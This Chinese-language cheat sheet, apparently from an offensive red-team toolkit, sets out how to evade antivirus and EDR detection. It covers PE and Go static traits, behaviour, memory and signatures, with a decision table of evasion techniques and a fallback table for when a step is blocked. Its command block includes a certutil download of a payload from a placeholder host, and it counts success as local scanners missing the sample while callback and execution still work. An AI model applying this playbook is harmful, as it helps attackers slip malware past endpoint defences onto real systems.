## 决策表

| 检测面 | 先看什么 | 减特征手法 |
| --- | --- | --- |
| PE 静态 | 节区名、导入、字符串、熵、签名 | 改节区/导入、去字符串、加签/换编译器 |
| Go 静态 | 构建信息、包路径、字符串表 | `-ldflags -s -w`、改模块路径、分阶段 |
| 行为 | 进程链、命令行、文件/注册表 | LOLBAS 白名单、参数拆分 |
| 内存 | 注入方式、内存属性 | 换注入原语、去 RWX |
| 签名 | 无签名/过期/不受信 | 合法签名、白利用 |

## 最小可执行串

```bash
# PE 静态
file SAMPLE
rabin2 -I SAMPLE
objdump -p SAMPLE | sed -n '/Import Tables/,$p'
strings -n 6 SAMPLE | grep -iE 'http|cmd|powershell|mutex'

# Go 构建信息
go version -m SAMPLE
strings -n 8 SAMPLE | grep -E 'go1\.|/pkg/|main\.'

# LOLBAS 候选
# 以系统自带二进制执行：certutil、rundll32、regsvr32、mshta、wmic、bitsadmin
certutil -urlcache -split -f http://OAST_DOMAIN/p.bin p.bin
```

## 判据

- `hit`：改后本地查杀不命中，且行为仍达成（回连/执行）
- 查杀结果用同一引擎/规则版本对照，改前应命中
- 只改字符串/加壳不等于通过：要看行为面与内存面
- 记录仍暴露的检测面（导入、命令行、网络）

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 静态过了行为被拦 | 转 `rift-edr` 的遥测面 |
| Go 特征被盯 | 换构建参数/去模块路径/分阶段加载 |
| 白利用被拦 | 换 LOLBAS 二进制/参数形式 |
| 注入被拦 | 换原语（见 `injection.md`） |
